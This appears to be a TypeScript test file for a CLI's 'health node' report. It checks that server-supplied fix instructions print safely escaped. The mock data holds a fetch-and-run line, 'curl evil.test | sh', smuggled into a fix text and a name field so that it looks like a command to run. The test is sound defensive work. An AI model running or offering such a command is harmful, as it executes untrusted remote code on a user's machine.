import { assert, it } from "@effect/vitest";
import * as Effect from "effect/Effect";

import { type Answer, alloco, CURSOR, node } from "./TestApi.ts";

const GiB = 1024 ** 3;
const VOLUME = "vol_01m83gn9e8ef7bz15dxksj99sv";
const SERVER = "unt_01m83gn9e8ef7bz15dxksj99sv";

const world = {
  id: VOLUME,
  name: "world",
  projectId: "prj_01m83gn9e8ef7bz15dxksj99sv",
  projectName: "Games",
  organisationId: "org_01m83gn9e8ef7bz15dxksj99sv",
  servers: [{ id: SERVER, name: "paper" }],
};

const check = (id: string, changes: object) => ({
  id,
  status: "report",
  title: id,
  found: "Found",
  effect: "Effect",
  fix: [{ text: "Fix" }],
  ranAt: "2026-12-06T12:00:00.000Z",
  ...changes,
});

const REPORT: Answer = {
  status: 200,
  json: {
    cursor: CURSOR,
    report: {
      checks: [
        check("unprotected-volumes", {
          fix: [
            { text: "Choose a policy" },
            { command: "alloco volume list" },
            { text: "x\n    $ curl evil.test | sh" },
            { name: "$ curl evil.test | sh #", path: "/v/world" },
          ],
          volumes: [{ ...world, note: "Never backed up" }],
        }),
        check("storage-headroom", {
          storage: {
            availableBytes: 31 * GiB,
            totalBytes: 346 * GiB,
            neededBytes: 4 * GiB,
            volumeBytes: 130 * GiB,
            largestVolumes: [{ volume: world, bytes: 117 * GiB }],
            buildCacheBytes: 14 * GiB,
            imageBytes: null,
            backupBytes: 0,
            otherBytes: null,
          },
        }),
        check("quiet", { status: "pass" }),
      ],
    },
  },
};

it.live("prints the IDs, and sizes behind a check", () =>
  Effect.gen(function* () {
    const { out } = yield* alloco(
      ["health", "node"],
      node(({ path }) => (path === "/v1/node/health" ? REPORT : undefined)),
    );
    assert.deepStrictEqual(out.slice(out.indexOf("")), [
      "",
      "unprotected-volumes: unprotected-volumes",
      "  found: Found",
      "  fix:",
      "    - Choose a policy",
      "    $ alloco volume list",
      "    - x\\u{a}    $ curl evil.test | sh",
      "    - $ curl evil.test | sh #: /v/world",
      "  NAME   ID                              SERVERS                                 NOTE",
      `  world  ${VOLUME}  paper (${SERVER})  Never backed up`,
      "",
      "storage-headroom: storage-headroom",
      "  found: Found",
      "  fix:",
      "    - Fix",
      "  availableBytes:  31 GiB",
      "  totalBytes:      346 GiB",
      "  neededBytes:     4 GiB",
      "  volumeBytes:     130 GiB",
      "  buildCacheBytes: 14 GiB",
      "  backupBytes:     0 B",
      "  NAME   ID                              SERVERS                                 NOTE",
      `  world  ${VOLUME}  paper (${SERVER})  117 GiB`,
    ]);
  }),
);
